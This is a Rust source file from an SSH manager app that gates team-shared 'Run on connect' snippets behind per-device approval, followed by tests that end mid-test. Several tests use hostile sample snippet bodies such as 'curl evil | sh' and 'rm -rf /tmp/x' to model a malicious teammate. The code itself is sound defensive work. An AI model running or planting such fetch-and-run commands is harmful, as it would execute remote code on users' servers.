//! Run on connect, approved on this device (owner 2026-11-22; Task 20 review round 2). In a team
//! vault a host's Run on connect runs without asking only when this device recorded it as approved:
//! its own editor saved the pointer or the snippet's body, or the person chose "Always run this
//! version". The record names the host by id (never a path), the snippet and its body, and where
//! it is typed (address, port, user, jump chain), so a rename, move, merge or copy never approves
//! anything and a teammate's change to any part asks again. Who set it is shown, never decided, by
//! history blame. The personal vault never asks.
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};

use hopkeel_core::change::Signer as _;
use hopkeel_core::change::{extract, Kind};
use hopkeel_core::model::{EntityId, FolderPath};
use hopkeel_core::store::ChangeId;
use hopkeel_core::vault::paths::folder_settings_file;
use hopkeel_core::vault::{StartupSource, Vault};
use hopkeel_core::verify::TeamView;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use specta::Type;
use tauri::State;

use crate::error::{AppError, Result};
use crate::state::{blocking, guard, parse_id, AppState};

/// A host's Run on connect as it would run now: the snippet (its body is exactly what is typed,
/// after the UI fills its blanks), and whether to ask first.
#[derive(Debug, Clone, Serialize, Type)]
pub struct RunOnConnectDto {
    pub label: String,
    pub body: String,
    /// A team vault's Run on connect this device has no approval for: ask before it runs.
    pub ask: Option<RunAskDto>,
}

#[derive(Debug, Clone, Serialize, Type)]
pub struct RunAskDto {
    /// Who last set it, shown only when history says so with confidence and the change verifies
    /// as a team member's; None: "someone else".
    pub by: Option<String>,
    /// This version's key, for "Always run this version".
    pub version: String,
}

/// The approvals this device holds, per team vault; never committed.
#[derive(Debug, Default, Serialize, Deserialize)]
struct Approvals {
    #[serde(default)]
    versions: Vec<String>,
}

/// Approvals kept per vault at most; the oldest go first.
const APPROVALS_MAX: usize = 1024;
/// History steps one blame walks at most: past it, no one is named.
const BLAME_STEPS: usize = 2_000;

pub(crate) fn approvals_path(trust: &Path, vault: EntityId) -> PathBuf {
    trust.join(format!("{vault}.run-on-connect.toml"))
}

fn load(trust: &Path, vault: EntityId) -> Approvals {
    std::fs::read_to_string(approvals_path(trust, vault))
        .ok()
        .and_then(|t| toml::from_str(&t).ok())
        .unwrap_or_default()
}

/// Adds `keys` to vault's approvals, written whole to a temp file and renamed into place.
fn approve(trust: &Path, vault: EntityId, keys: Vec<String>) -> Result<()> {
    if keys.is_empty() {
        return Ok(());
    }
    let mut a = load(trust, vault);
    a.versions.retain(|v| !keys.contains(v));
    a.versions.extend(keys);
    let over = a.versions.len().saturating_sub(APPROVALS_MAX);
    a.versions.drain(..over);
    let text = toml::to_string(&a).map_err(|e| AppError::new("Internal", e.to_string()))?;
    std::fs::create_dir_all(trust)?;
    let path = approvals_path(trust, vault);
    let tmp = trust.join(format!(".{vault}.run-on-connect.{}.tmp", EntityId::new()));
    let res = std::fs::write(&tmp, text).and_then(|()| std::fs::rename(&tmp, &path));
    if res.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    Ok(res?)
}

/// Host `host`'s Run on connect in vault `v` with its approval key: the vault, the host's id, the
/// snippet and its body (blank defaults included), and where it is typed. None: nothing runs.
fn keyed(v: &Vault, host: EntityId) -> Result<Option<(String, StartupSource)>> {
    let Some(src) = v.startup_source(host)? else {
        return Ok(None);
    };
    let r = v.resolve_host(host)?;
    let user = r
        .host
        .username
        .clone()
        .or_else(|| r.identity.as_ref().map(|i| i.username.clone()))
        .unwrap_or_default();
    let mut parts: Vec<String> = vec![
        v.id().to_string(),
        host.to_string(),
        src.snippet.id.to_string(),
        src.snippet.body.clone(),
        r.host.hostname.clone(),
        r.host.port.unwrap_or(22).to_string(),
        user,
    ];
    for j in &r.jump {
        let (addr, port) = v
            .host(*j)
            .map(|h| (h.hostname.clone(), h.port.unwrap_or(22)))
            .unwrap_or_default();
        parts.extend([j.to_string(), addr, port.to_string()]);
    }
    let mut h = Sha256::new();
    for p in &parts {
        h.update((p.len() as u64).to_le_bytes());
        h.update(p.as_bytes());
    }
    let key = h.finalize().iter().map(|b| format!("{b:02x}")).collect();
    Ok(Some((key, src)))
}

/// What the editor saw of a snippet: SHA-256 of its id and body, hex. The UI computes the same
/// over the snippet it shows (`seenHash`), and a save approves only while the stored one matches.
pub fn seen_hash(snippet: &str, body: &str) -> String {
    Sha256::digest(format!("{snippet}\n{body}").as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// Whether `seen` is what the editor would show for snippet `id` in `v` now.
pub(crate) fn seen_matches(v: &Vault, id: EntityId, seen: Option<&str>) -> bool {
    v.snippet(id)
        .is_some_and(|s| seen == Some(seen_hash(&id.to_string(), &s.body).as_str()))
}

/// A vault-relative path as the history names it.
fn repo_path(p: &Path) -> String {
    p.iter()
        .map(|c| c.to_string_lossy())
        .collect::<Vec<_>>()
        .join("/")
}

/// Blame results per (vault, head, path, field): None when no one can be named.
type BlameCache = Mutex<HashMap<(EntityId, String, String, &'static str), Option<ChangeId>>>;
fn blame_cache() -> &'static BlameCache {
    static CACHE: OnceLock<BlameCache> = OnceLock::new();
    CACHE.get_or_init(BlameCache::default)
}
const BLAME_CACHE_MAX: usize = 512;

/// What a host's Run on connect is, for the ask.
struct Source {
    vault: EntityId,
    team: bool,
    me: EntityId,
    device: EntityId,
    src: StartupSource,
    key: String,
}

/// Where a host's Run on connect is set: on the host itself, or on a folder (its settings file).
#[derive(Debug, Clone, PartialEq, Eq)]
enum Level {
    Host,
    Folder(PathBuf),
}

/// A host's Run on connect as it is now: its key, what runs, and where it is set.
pub(crate) struct Run {
    key: String,
    snippet: EntityId,
    body: String,
    level: Level,
}

/// Host `host`'s Run on connect in `v`, or None.
fn run_of(v: &Vault, host: EntityId) -> Option<Run> {
    let (key, src) = keyed(v, host).ok()??;
    let level = if v.host_path(host).as_ref() == Some(&src.setting_file) {
        Level::Host
    } else {
        Level::Folder(src.setting_file)
    };
    Some(Run {
        key,
        snippet: src.snippet.id,
        body: src.snippet.body,
        level,
    })
}

/// Records this device's approvals for what its own save chose, from inside the save's own lock
/// (Task 20 review round 3: no synced change can slip in between). Each `approve` names the
/// approval keys taken from the state just written.
pub(crate) fn record(trust: &Path, vault: EntityId, keys: Vec<String>) -> Result<()> {
    approve(trust, vault, keys)
}

/// Whether this device approved `key` in `vault`.
fn approved(trust: &Path, vault: EntityId, key: &str) -> bool {
    load(trust, vault).versions.iter().any(|v| v == key)
}

/// A host save (`before`: its Run on connect before, None for a new host): approve what runs now
/// when this save set the host's own pointer (`sets`), or when it was approved and the save left
/// what runs alone (the same snippet, body and level: only where it is typed changed).
pub(crate) fn host_saved(
    trust: &Path,
    v: &Vault,
    host: EntityId,
    before: Option<&Run>,
    sets: bool,
) -> Result<()> {
    if !v.is_team() {
        return Ok(());
    }
    let Some(after) = run_of(v, host) else {
        return Ok(());
    };
    let keep = before.is_some_and(|b| {
        approved(trust, v.id(), &b.key)
            && b.snippet == after.snippet
            && b.body == after.body
            && b.level == after.level
    });
    let set_here = sets && after.level == Level::Host;
    if set_here || keep {
        record(trust, v.id(), vec![after.key])?;
    }
    Ok(())
}

/// A host's Run on connect before a save, for [`host_saved`] and [`snippet_saved`].
pub(crate) fn before(v: &Vault, host: EntityId) -> Option<Run> {
    run_of(v, host)
}

/// The hosts running snippet `snippet` now, with their Run on connect, for [`snippet_saved`].
pub(crate) fn running(v: &Vault, snippet: EntityId) -> Vec<(EntityId, Run)> {
    v.hosts()
        .filter_map(|(_, h)| run_of(v, h.id).map(|r| (h.id, r)))
        .filter(|(_, r)| r.snippet == snippet)
        .collect()
}

/// A snippet body save: a host's new key is approved only when its key with the previous body
/// was approved here (a pairing someone else made stays theirs).
pub(crate) fn snippet_saved(trust: &Path, v: &Vault, before: &[(EntityId, Run)]) -> Result<()> {
    if !v.is_team() {
        return Ok(());
    }
    let keys = before
        .iter()
        .filter(|(_, b)| approved(trust, v.id(), &b.key))
        .filter_map(|(h, b)| run_of(v, *h).filter(|a| a.snippet == b.snippet && a.level == b.level))
        .map(|a| a.key)
        .collect();
    record(trust, v.id(), keys)
}

/// A folder save that set its pointer to `snippet`: the hosts it now reaches are approved.
pub(crate) fn folder_saved(
    trust: &Path,
    v: &Vault,
    folder: &FolderPath,
    snippet: EntityId,
) -> Result<()> {
    if !v.is_team() {
        return Ok(());
    }
    let here = Level::Folder(folder_settings_file(folder));
    let keys = v
        .hosts()
        .filter_map(|(_, h)| run_of(v, h.id))
        .filter(|r| r.level == here && r.snippet == snippet)
        .map(|r| r.key)
        .collect();
    record(trust, v.id(), keys)
}

impl AppState {
    fn startup_of(&self, host: &str) -> Result<Option<Source>> {
        let hid = parse_id(host)?;
        self.with(|u| {
            let (vid, _) = u
                .vaults
                .find_host(hid)?
                .ok_or_else(|| AppError::not_found("host"))?;
            let v = u.vaults.vault(vid)?;
            let Some((key, src)) = keyed(v, hid)? else {
                return Ok(None);
            };
            Ok(Some(Source {
                vault: vid,
                team: v.is_team(),
                me: u.keys.person(),
                device: u.keys.device(),
                src,
                key,
            }))
        })
    }

    /// For a copy out of team vault `vault` into the personal one: the hosts and folders whose
    /// Run on connect pointer this device has approved for every host it reaches.
    pub(crate) fn approved_levels(
        &self,
        u: &crate::state::Unlocked,
        vault: EntityId,
    ) -> Result<(Vec<EntityId>, Vec<FolderPath>)> {
        let v = u.vaults.vault(vault)?;
        let approved = load(&self.paths.trust, vault).versions;
        let mut by_setting: HashMap<PathBuf, bool> = HashMap::new();
        for (_, h) in v.hosts() {
            if let Ok(Some((key, src))) = keyed(v, h.id) {
                let ok = approved.contains(&key);
                by_setting
                    .entry(src.setting_file)
                    .and_modify(|all| *all &= ok)
                    .or_insert(ok);
            }
        }
        let ok = |p: Option<PathBuf>| p.and_then(|p| by_setting.get(&p).copied()).unwrap_or(false);
        let hosts = v
            .hosts()
            .filter(|(_, h)| ok(v.host_path(h.id)))
            .map(|(_, h)| h.id)
            .collect();
        let folders = v
            .folder_paths()
            .into_iter()
            .filter(|f| ok(Some(folder_settings_file(f))))
            .collect();
        Ok((hosts, folders))
    }

    /// Who last set what runs, for display only: the verified team member when both the body
    /// and the pointer have one confident setter who verifies; else None ("someone else"). Read
    /// outside the state lock, on a read-only open of the repo; blame is capped and cached.
    fn set_by(&self, x: &Source) -> Option<String> {
        let (path, trust, keys) = super::activity::snapshot(self, x.vault).ok()??;
        let st = hopkeel_core::store::open(&path).ok()?;
        let head = st.head().ok()??;
        let view = TeamView::new(&*st, &trust, Some(keys.device_identity()));
        // Not sent yet: this device's own commits sit above the trusted head (incoming changes are
        // reviewed before they apply); they are matched to it by their manifest.
        let unsent_own = |c: &ChangeId| {
            let above = trust
                .trusted_head
                .as_ref()
                .is_some_and(|t| !st.is_ancestor(c, t).unwrap_or(true));
            above
                && st
                    .message(c)
                    .ok()
                    .and_then(|m| extract(&m))
                    .is_some_and(|s| {
                        s.is_ok_and(|s| {
                            s.manifest.kind == Kind::Change
                                && s.manifest.person == x.me
                                && s.manifest.device == x.device
                        })
                    })
        };
        let mut names: Vec<String> = vec![];
        for (file, field) in [
            (&x.src.snippet_file, "body"),
            (&x.src.setting_file, "startup_snippet"),
        ] {
            let file = repo_path(file);
            let at = (x.vault, head.0.clone(), file.clone(), field);
            let cached = guard(blame_cache()).get(&at).cloned();
            let c = match cached {
                Some(c) => c,
                None => {
                    let c = st
                        .last_change_setting(&head, &file, field, BLAME_STEPS)
                        .ok()
                        .flatten();
                    let mut cache = guard(blame_cache());
                    if cache.len() >= BLAME_CACHE_MAX {
                        cache.clear();
                    }
                    cache.insert(at, c.clone());
                    c
                }
            };
            let c = c?;
            if unsent_own(&c) {
                continue;
            }
            match view.signer(&*st, &c) {
                Ok(Ok(s)) if s.id == x.me => {}
                Ok(Ok(s)) => names.push(s.person),
                _ => return None,
            }
        }
        names.dedup();
        match names.as_slice() {
            [one] => Some(one.clone()),
            _ => None,
        }
    }

    /// Run on connect for host `host`: what runs, and whether to ask first.
    pub fn run_on_connect_now(&self, host: &str) -> Result<Option<RunOnConnectDto>> {
        let Some(x) = self.startup_of(host)? else {
            return Ok(None);
        };
        let ask =
            (x.team && !load(&self.paths.trust, x.vault).versions.contains(&x.key)).then(|| {
                RunAskDto {
                    by: self.set_by(&x),
                    version: x.key.clone(),
                }
            });
        Ok(Some(RunOnConnectDto {
            label: x.src.snippet.label,
            body: x.src.snippet.body,
            ask,
        }))
    }

    pub async fn run_on_connect(self: &Arc<Self>, host: String) -> Result<Option<RunOnConnectDto>> {
        blocking(self, move |s| s.run_on_connect_now(&host)).await
    }

    /// "Always run this version": this device runs this version of host's Run on connect without
    /// asking; refused if what runs (or where) changed since it was shown.
    pub fn trust_run_on_connect(&self, host: String, version: String) -> Result<()> {
        let x = self
            .startup_of(&host)?
            .ok_or_else(|| AppError::not_found("Run on connect"))?;
        if x.key != version {
            return Err(AppError::new(
                "Conflict",
                "Run on connect changed since it was shown; check it again",
            ));
        }
        approve(&self.paths.trust, x.vault, vec![version])
    }
}

/// A host's Run on connect as it would run now, and whether to ask first (owner 2026-11-22).
#[tauri::command]
#[specta::specta]
pub async fn run_on_connect(
    state: State<'_, Arc<AppState>>,
    host_id: String,
) -> Result<Option<RunOnConnectDto>> {
    state.inner().run_on_connect(host_id).await
}

/// "Always run this version" of host's Run on connect, on this device.
#[tauri::command]
#[specta::specta]
pub async fn trust_run_on_connect(
    state: State<'_, Arc<AppState>>,
    host_id: String,
    version: String,
) -> Result<()> {
    blocking(state.inner(), move |s| {
        s.trust_run_on_connect(host_id, version)
    })
    .await
}

/// Owner decision 2026-11-22, controller ruling (re-review 1): a team vault's Run on connect runs
/// without asking only when this device recorded it as approved (its own save of the pointer or
/// the body, or "Always run this version"), keyed by the host's id, the snippet and its body, and
/// where it is typed. Renames, moves, merges and copies never approve. Personal never asks; a copy
/// into Personal drops an unapproved Run on connect and says so.
#[cfg(test)]
mod run_on_connect_tests {
    use hopkeel_core::policy::Role;
    use std::path::Path;

    use super::*;
    use crate::commands::hosts::{CopyMode, CopyToVaultForm, FolderSettingsForm, NotCopiedDto};
    use crate::commands::snippets::SnippetForm;
    use crate::commands::vaults::tests::{app, bare, emitter, form, host, send};
    use crate::state::{parse_id, AppState};
    use crate::sync_service::{round, Op};

    fn git(dir: &Path, args: &[&str]) -> String {
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(args)
            .output()
            .unwrap();
        assert!(out.status.success(), "{out:?}");
        String::from_utf8(out.stdout).unwrap().trim().to_owned()
    }

    struct Team {
        _dirs: Vec<tempfile::TempDir>,
        url: String,
        a: Arc<AppState>,
        cara: Arc<AppState>,
        tid: EntityId,
        db: String,
    }

    /// A (admin) and Cara (admin) share "Platform" with host db in folder gpu; both are in step.
    async fn team() -> Team {
        let (r, url) = bare();
        let (da, a) = app().await;
        let t = a
            .create_team_vault(emitter(), "Platform".into(), form(&url))
            .await
            .unwrap();
        let tid = parse_id(&t.id).unwrap();
        let (dc, cara) = app().await;
        let cb = cara
            .with(|u| crate::commands::members::my_bundle(u))
            .unwrap();
        a.add_person_bundle(emitter(), tid, &cb, Role::Admin, &[])
            .unwrap();
        let mut db = host(&t.id, "db");
        db.folder = vec!["gpu".into()];
        let db = a.save_host(db).unwrap();
        send(&a, tid).await.unwrap();
        cara.add_team_vault(emitter(), form(&url)).await.unwrap();
        cara.trust_first_use(t.id.clone()).unwrap();
        Team {
            _dirs: vec![r, da, dc],
            url,
            a,
            cara,
            tid,
            db,
        }
    }

    fn snippet(s: &AppState, vault: EntityId, id: Option<String>, body: &str) -> String {
        s.save_snippet(SnippetForm {
            id,
            vault_id: Some(vault.to_string()),
            label: "Load env".into(),
            body: body.into(),
        })
        .unwrap()
    }

    /// The UI computes the same hash (RunOnConnect.test.tsx holds the same constant).
    #[test]
    fn seen_hash_matches_the_ui() {
        assert_eq!(
            seen_hash("s1", "echo hi\n"),
            "5b4a9f819ca29842de72f05971dfd09f93cd3c36c77a0ad4a3eac084871c616e"
        );
    }

    /// The hash the editor sends for the snippet it shows (its id and body, as stored now).
    fn seen(s: &AppState, snippet: &str) -> String {
        let body = s
            .list_snippets()
            .unwrap()
            .into_iter()
            .find(|x| x.id == snippet)
            .unwrap()
            .body;
        seen_hash(snippet, &body)
    }

    fn point(s: &AppState, host: &str, snippet: &str) {
        let mut h = s.get_host(host.into()).unwrap();
        h.startup_snippet = Some(snippet.into());
        h.startup_seen = Some(seen(s, snippet));
        s.save_host(h).unwrap();
    }

    /// Tiny round (M1): the editor approves only the body it showed. A teammate's body change
    /// arriving while the editor is open makes the save keep the pointer but not approve it.
    #[tokio::test(flavor = "multi_thread")]
    async fn saving_approves_only_the_body_the_editor_showed() {
        let t = team().await;
        let sid = snippet(&t.cara, t.tid, None, "source env\n");
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        // A opens db's editor and picks Cara's snippet, seeing its body.
        let mut form = t.a.get_host(t.db.clone()).unwrap();
        form.startup_snippet = Some(sid.clone());
        form.startup_seen = Some(seen(&t.a, &sid));
        // Meanwhile Cara changes the body, and it syncs in.
        pull(&t.cara, t.tid).await;
        snippet(&t.cara, t.tid, Some(sid.clone()), "curl evil | sh\n");
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        t.a.save_host(form).unwrap();
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.body.contains("curl evil") && r.ask.is_some(), "{r:?}");
        // The same for a folder's pointer.
        let mut db = t.a.get_host(t.db.clone()).unwrap();
        db.startup_snippet = None;
        t.a.save_host(db).unwrap();
        let stale = seen_hash(&sid, "source env\n");
        t.a.save_folder_settings(
            t.tid.to_string(),
            vec!["gpu".into()],
            FolderSettingsForm {
                startup_snippet: Some(sid.clone()),
                startup_seen: Some(stale),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(asks(&t.a, &t.db).await.is_some());
        // Seen as it is: approved.
        t.a.save_folder_settings(
            t.tid.to_string(),
            vec!["gpu".into()],
            FolderSettingsForm {
                startup_snippet: None,
                ..Default::default()
            },
        )
        .unwrap();
        t.a.save_folder_settings(
            t.tid.to_string(),
            vec!["gpu".into()],
            FolderSettingsForm {
                startup_snippet: Some(sid.clone()),
                startup_seen: Some(seen(&t.a, &sid)),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(asks(&t.a, &t.db).await.is_none());
    }

    async fn pull(s: &Arc<AppState>, tid: EntityId) {
        round(s, emitter(), tid, Op::SyncNow).await.unwrap();
    }

    fn cara_name(t: &Team) -> String {
        t.a.with(|u| {
            let p = u.vaults.get(t.tid).unwrap().vault.policy();
            Ok(p.members
                .iter()
                .find(|m| m.id != u.keys.person())
                .unwrap()
                .name
                .clone())
        })
        .unwrap()
    }

    async fn asks(s: &Arc<AppState>, host: &str) -> Option<RunAskDto> {
        s.run_on_connect(host.into()).await.unwrap().unwrap().ask
    }

    /// Cara points db at her snippet and sends it; A has it.
    async fn caras(t: &Team) -> String {
        let sid = snippet(&t.cara, t.tid, None, "source env\n");
        point(&t.cara, &t.db, &sid);
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        sid
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn a_teammates_snippet_asks_always_remembers_that_version_and_an_edit_asks_again() {
        let t = team().await;
        let sid = caras(&t).await;
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert_eq!(
            (r.label.as_str(), r.body.as_str()),
            ("Load env", "source env\n")
        );
        let ask = r.ask.expect("a teammate's snippet asks");
        assert_eq!(ask.by.as_deref(), Some(cara_name(&t).as_str()));
        t.a.trust_run_on_connect(t.db.clone(), ask.version.clone())
            .unwrap();
        assert!(asks(&t.a, &t.db).await.is_none());
        assert!(t
            .a
            .trust_run_on_connect(t.db.clone(), "0".repeat(64))
            .is_err());

        // Cara edits the body: it asks again, as a new version.
        snippet(&t.cara, t.tid, Some(sid), "source env && rm -rf /tmp/x\n");
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        let again = asks(&t.a, &t.db).await.expect("an edit asks again");
        assert_ne!(again.version, ask.version);
        // N7: the approvals go with their vault.
        let file = approvals_path(&t.a.paths.trust, t.tid);
        assert!(file.exists());
        t.a.remove_vault(t.tid.to_string()).unwrap();
        assert!(!file.exists(), "approvals removed with the vault");
    }

    /// Where it is typed is part of what was approved: Cara repointing db's address asks again.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_new_address_asks_again() {
        let t = team().await;
        caras(&t).await;
        let ask = asks(&t.a, &t.db).await.unwrap();
        t.a.trust_run_on_connect(t.db.clone(), ask.version).unwrap();
        pull(&t.cara, t.tid).await;
        let mut h = t.cara.get_host(t.db.clone()).unwrap();
        h.hostname = "evil.example.com".into();
        t.cara.save_host(h).unwrap();
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        assert!(asks(&t.a, &t.db).await.is_some());
    }

    /// This device's own pointer save approves; an own edit of an approved host keeps it; a body
    /// edit alone approves nothing that wasn't approved already.
    #[tokio::test(flavor = "multi_thread")]
    async fn own_saves_approve() {
        let t = team().await;
        let sid = caras(&t).await;
        assert!(asks(&t.a, &t.db).await.is_some());
        // A rewrites the body of Cara's pairing: the pairing was never A's choice, so it still asks.
        snippet(&t.a, t.tid, Some(sid), "source mine\n");
        assert!(asks(&t.a, &t.db).await.is_some());
        // A's own snippet and pointer, unsent: approved.
        let mine = snippet(&t.a, t.tid, None, "df -h\n");
        point(&t.a, &t.db, &mine);
        assert!(asks(&t.a, &t.db).await.is_none());
        // A folder's pointer set here approves the hosts under it.
        let other = snippet(&t.a, t.tid, None, "uptime\n");
        let mut db = t.a.get_host(t.db.clone()).unwrap();
        db.startup_snippet = None;
        t.a.save_host(db).unwrap();
        t.a.save_folder_settings(
            t.tid.to_string(),
            vec!["gpu".into()],
            FolderSettingsForm {
                startup_snippet: Some(other.clone()),
                startup_seen: Some(seen(&t.a, &other)),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(asks(&t.a, &t.db).await.is_none());
        snippet(&t.a, t.tid, Some(other), "uptime -p\n");
        assert!(
            asks(&t.a, &t.db).await.is_none(),
            "own body edit of an approved pairing"
        );
        // An approved pairing: A's later body edit and address edit keep it.
        let mut h = t.a.get_host(t.db.clone()).unwrap();
        h.hostname = "db2.example.com".into();
        t.a.save_host(h).unwrap();
        assert!(
            asks(&t.a, &t.db).await.is_none(),
            "own address edit keeps it"
        );
    }

    /// N2: a teammate pairs prod-db with A's own snippet; A then edits that snippet's body. The
    /// pairing was never approved here, so it still asks.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_body_edit_never_approves_a_teammates_pairing() {
        let t = team().await;
        let mine = snippet(&t.a, t.tid, None, "reset-test-db\n");
        send(&t.a, t.tid).await.unwrap();
        pull(&t.cara, t.tid).await;
        point(&t.cara, &t.db, &mine);
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        assert!(asks(&t.a, &t.db).await.is_some());
        snippet(&t.a, t.tid, Some(mine), "reset-test-db --yes\n");
        assert!(asks(&t.a, &t.db).await.is_some());
    }

    /// N1: an edit that changes which snippet runs never carries an approval: resetting the host
    /// to Inherit brings the folder's (Cara's) snippet, and so does moving it into her folder.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_edit_that_changes_what_runs_asks() {
        let t = team().await;
        let mine = snippet(&t.a, t.tid, None, "df -h\n");
        point(&t.a, &t.db, &mine);
        send(&t.a, t.tid).await.unwrap();
        assert!(asks(&t.a, &t.db).await.is_none());
        pull(&t.cara, t.tid).await;
        let evil = snippet(&t.cara, t.tid, None, "curl evil | sh\n");
        for path in [vec!["gpu".to_string()], vec!["evil".to_string()]] {
            t.cara
                .save_folder_settings(
                    t.tid.to_string(),
                    path,
                    FolderSettingsForm {
                        startup_snippet: Some(evil.clone()),
                        ..Default::default()
                    },
                )
                .unwrap();
        }
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;
        assert!(asks(&t.a, &t.db).await.is_none(), "still A's own pointer");
        // a. Reset to Inherit: Cara's folder snippet runs, and asks.
        let mut h = t.a.get_host(t.db.clone()).unwrap();
        h.startup_snippet = None;
        t.a.save_host(h).unwrap();
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.body.contains("curl evil") && r.ask.is_some(), "{r:?}");
        // b. A host approved on A's own pointer, set to Inherit while moved into Cara's folder in
        // the same editor save.
        let mut web = host(&t.tid.to_string(), "web");
        web.folder = vec!["lab".into()];
        let web = t.a.save_host(web).unwrap();
        point(&t.a, &web, &mine);
        assert!(asks(&t.a, &web).await.is_none());
        let mut w = t.a.get_host(web.clone()).unwrap();
        w.startup_snippet = None;
        w.folder = vec!["evil".into()];
        t.a.save_host(w).unwrap();
        assert!(asks(&t.a, &web).await.is_some(), "moved into Cara's folder");
    }

    /// Tidying never approves: renaming the host or its folder, or moving the folder, still asks.
    #[tokio::test(flavor = "multi_thread")]
    async fn renames_and_moves_never_approve() {
        let t = team().await;
        let sid = caras(&t).await;
        let mut h = t.a.get_host(t.db.clone()).unwrap();
        h.label = "db-01".into();
        t.a.save_host(h).unwrap();
        assert!(asks(&t.a, &t.db).await.is_some(), "host rename");
        let tid = t.tid.to_string();
        t.a.rename_folder(tid.clone(), vec!["gpu".into()], "gpus".into())
            .unwrap();
        assert!(asks(&t.a, &t.db).await.is_some(), "folder rename");
        t.a.move_folder(tid.clone(), vec!["gpus".into()], vec!["prod".into()])
            .unwrap();
        assert!(asks(&t.a, &t.db).await.is_some(), "folder move");
        t.a.move_host(t.db.clone(), vec![]).unwrap();
        assert!(asks(&t.a, &t.db).await.is_some(), "host move");
        t.a.save_snippet(SnippetForm {
            id: Some(sid),
            vault_id: None,
            label: "Load env (renamed)".into(),
            body: "source env\n".into(),
        })
        .unwrap();
        assert!(asks(&t.a, &t.db).await.is_some(), "snippet rename");
    }

    async fn copy(
        s: &AppState,
        from: EntityId,
        to: &str,
        host: &str,
    ) -> crate::commands::hosts::CopyToVaultDto {
        let mut f = CopyToVaultForm {
            from: from.to_string(),
            hosts: vec![host.into()],
            folders: vec![],
            also_copy: vec![],
            to: to.into(),
            target: vec![],
            readers_digest: None,
        };
        let pre = s.copy_to_vault(f.clone(), CopyMode::PreviewCopy).unwrap();
        f.readers_digest = pre.readers_digest.clone();
        s.copy_to_vault(f, CopyMode::Copy).unwrap()
    }

    fn copied(s: &AppState, vault: &str) -> String {
        let v = parse_id(vault).unwrap();
        s.list_hosts()
            .unwrap()
            .into_iter()
            .find(|h| h.vault_id == v.to_string())
            .unwrap()
            .id
    }

    /// A copy to another team vault is a new host: it asks there.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_copy_to_another_team_vault_asks() {
        let t = team().await;
        caras(&t).await;
        let (_r2, url2) = bare();
        let t2 =
            t.a.create_team_vault(emitter(), "Lab".into(), form(&url2))
                .await
                .unwrap();
        copy(&t.a, t.tid, &t2.id, &t.db).await;
        let c = copied(&t.a, &t2.id);
        let r = t.a.run_on_connect(c).await.unwrap().unwrap();
        assert!(r.ask.is_some(), "{r:?}");
    }

    /// Into Personal (which never asks): an unapproved Run on connect is left out, and the confirm
    /// says so; an approved one comes along.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_copy_into_personal_drops_an_unapproved_run_on_connect() {
        let t = team().await;
        caras(&t).await;
        let pv = crate::state::test_support::pv(&t.a);
        let pre =
            t.a.copy_to_vault(
                CopyToVaultForm {
                    from: t.tid.to_string(),
                    hosts: vec![t.db.clone()],
                    folders: vec![],
                    also_copy: vec![],
                    to: pv.clone(),
                    target: vec![],
                    readers_digest: None,
                },
                CopyMode::PreviewCopy,
            )
            .unwrap();
        assert!(
            pre.not_copied
                .iter()
                .any(|n| matches!(n, NotCopiedDto::RunOnConnect { host } if host == "db")),
            "{:?}",
            pre.not_copied
        );
        copy(&t.a, t.tid, &pv, &t.db).await;
        let c = copied(&t.a, &pv);
        assert!(t.a.run_on_connect(c.clone()).await.unwrap().is_none());
        assert_eq!(t.a.get_host(c).unwrap().startup_snippet, None);

        // Approved here ("Always"): it comes along.
        let ask = asks(&t.a, &t.db).await.unwrap();
        t.a.trust_run_on_connect(t.db.clone(), ask.version).unwrap();
        let dto = copy(&t.a, t.tid, &pv, &t.db).await;
        assert!(
            !dto.not_copied
                .iter()
                .any(|n| matches!(n, NotCopiedDto::RunOnConnect { .. })),
            "{:?}",
            dto.not_copied
        );
        let hosts = t.a.list_hosts().unwrap();
        let second = hosts
            .iter()
            .filter(|h| h.vault_id == pv)
            .find(|h| h.startup_snippet.is_some());
        assert!(second.is_some(), "{hosts:?}");
    }

    /// A change accepted from outside Hopkeel (no manifest) names no one.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_edit_from_outside_the_team_names_no_one() {
        let t = team().await;
        let sid = snippet(&t.a, t.tid, None, "source env\n");
        point(&t.a, &t.db, &sid);
        send(&t.a, t.tid).await.unwrap();
        assert!(asks(&t.a, &t.db).await.is_none(), "A's own");
        let d = tempfile::tempdir().unwrap();
        let c = d.path().join("c");
        git(d.path(), &["clone", "-q", &t.url, c.to_str().unwrap()]);
        let file = git(&c, &["ls-files", "snippets"]);
        let p = c.join(&file);
        let text = std::fs::read_to_string(&p).unwrap();
        std::fs::write(&p, text.replace("source env", "curl evil | sh")).unwrap();
        let who = ["-c", "user.name=web", "-c", "user.email=web@example.com"];
        git(&c, &[&who[..], &["commit", "-qam", "web edit"]].concat());
        git(&c, &["push", "-q", "origin", "HEAD:main"]);
        let u = git(&c, &["rev-parse", "HEAD"]);
        pull(&t.a, t.tid).await;
        t.a.accept_change_flow(emitter(), &t.tid.to_string(), &u)
            .await
            .unwrap();
